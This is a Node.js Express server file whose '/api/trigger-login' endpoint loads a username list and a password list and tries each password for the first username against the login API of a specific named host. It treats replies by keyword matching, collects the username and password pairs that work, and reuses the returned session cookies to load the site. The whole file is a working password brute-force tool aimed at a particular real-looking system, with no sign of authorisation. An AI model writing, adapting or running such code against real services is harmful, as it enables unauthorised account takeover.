import fs from 'node:fs/promises';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import express from 'express';
import axios from 'axios';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
const PORT = process.env.PORT || 3000;

const TARGET_ORIGIN = 'https://vision.hmwsinc.com:4200';
const USERS_PATH = path.join(__dirname, 'users.txt');
const PASSWORDS_PATH = path.join(__dirname, 'passwords.txt');

const httpClient = axios.create({
  baseURL: TARGET_ORIGIN,
  timeout: 15000,
  headers: {
    Accept: 'application/json, text/plain, */*',
    'X-Requested-With': 'XMLHttpRequest',
  },
});

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

function parseTextRows(rawText) {
  return rawText
    .split(/\r?\n/)
    .map((entry) => entry.trim())
    .filter((entry) => entry.length > 0);
}

async function loadCredentialsFromFiles() {
  const [usersRaw, passwordsRaw] = await Promise.all([
    fs.readFile(USERS_PATH, 'utf8'),
    fs.readFile(PASSWORDS_PATH, 'utf8'),
  ]);

  return {
    users: parseTextRows(usersRaw),
    passwords: parseTextRows(passwordsRaw),
  };
}

function buildCookieString(responseHeaders) {
  const setCookieList = responseHeaders?.['set-cookie'];
  if (!Array.isArray(setCookieList) || setCookieList.length === 0) {
    return '';
  }

  return setCookieList
    .map((cookieEntry) => cookieEntry.split(';')[0]?.trim())
    .filter(Boolean)
    .join('; ');
}

function evaluateLoginResult(payload, httpStatus) {
  if (httpStatus < 200 || httpStatus >= 300) {
    return false;
  }

  if (typeof payload === 'boolean') {
    return payload;
  }

  if (typeof payload === 'string') {
    const normalized = payload.toLowerCase();
    const hasFailureWord = [
      'invalid',
      'fail',
      'failed',
      'incorrect',
      'error',
      'unauthorized',
      'denied',
    ].some((word) => normalized.includes(word));

    if (hasFailureWord) {
      return false;
    }

    return ['success', 'ok', 'authenticated', 'logged in', 'welcome'].some((word) =>
      normalized.includes(word)
    );
  }

  if (payload && typeof payload === 'object') {
    if (
      payload.success === false ||
      payload.ok === false ||
      payload.authenticated === false ||
      payload.loggedIn === false ||
      Boolean(payload.error)
    ) {
      return false;
    }

    if (
      payload.success === true ||
      payload.ok === true ||
      payload.authenticated === true ||
      payload.loggedIn === true ||
      Boolean(payload.token)
    ) {
      return true;
    }
  }

  return true;
}

async function requestLogin(username, password) {
  const response = await httpClient.get('/api/login', {
    params: {
      user: username,
      pass: password,
      _t: Date.now(),
    },
    headers: {
      'Content-Type': 'application/json',
      Accept: 'application/json',
      'Cache-Control': 'no-cache',
    },
  });

  return {
    status: response.status,
    data: response.data,
    cookieString: buildCookieString(response.headers),
  };
}

async function fetchRootHtml(cookieString) {
  await httpClient.get('/', {
    params: { _t: Date.now() },
    responseType: 'text',
    headers: {
      Accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
      ...(cookieString ? { Cookie: cookieString } : {}),
    },
  });
}

app.post('/api/trigger-login', async (req, res) => {
  let users = [];
  let passwords = [];

  try {
    ({ users, passwords } = await loadCredentialsFromFiles());
  } catch {
    return res.status(500).json({
      successCount: 0,
      failedCount: 0,
      matchedList: [],
      error: 'Hindi mabasa ang users.txt o passwords.txt.',
    });
  }

  if (users.length === 0 || passwords.length === 0) {
    return res.status(400).json({
      successCount: 0,
      failedCount: 0,
      matchedList: [],
      error: 'Walang laman ang users.txt o passwords.txt.',
    });
  }

  // Unang username row lang muna, at row by row sa passwords.txt
  const targetUser = users[0];
  let successCount = 0;
  let failedCount = 0;
  const matchedList = [];

  for (const candidatePassword of passwords) {
    try {
      const loginResult = await requestLogin(targetUser, candidatePassword);
      const isValid = evaluateLoginResult(loginResult.data, loginResult.status);

      if (isValid) {
        await fetchRootHtml(loginResult.cookieString).catch(() => {});
        successCount += 1;
        matchedList.push({
          username: targetUser,
          password: candidatePassword,
        });
      } else {
        failedCount += 1;
      }
    } catch {
      failedCount += 1;
    }
  }

  return res.json({
    activeUser: targetUser,
    successCount,
    failedCount,
    matchedList,
  });
});

app.listen(PORT, () => {
  console.log('Server running on port ' + PORT);
});
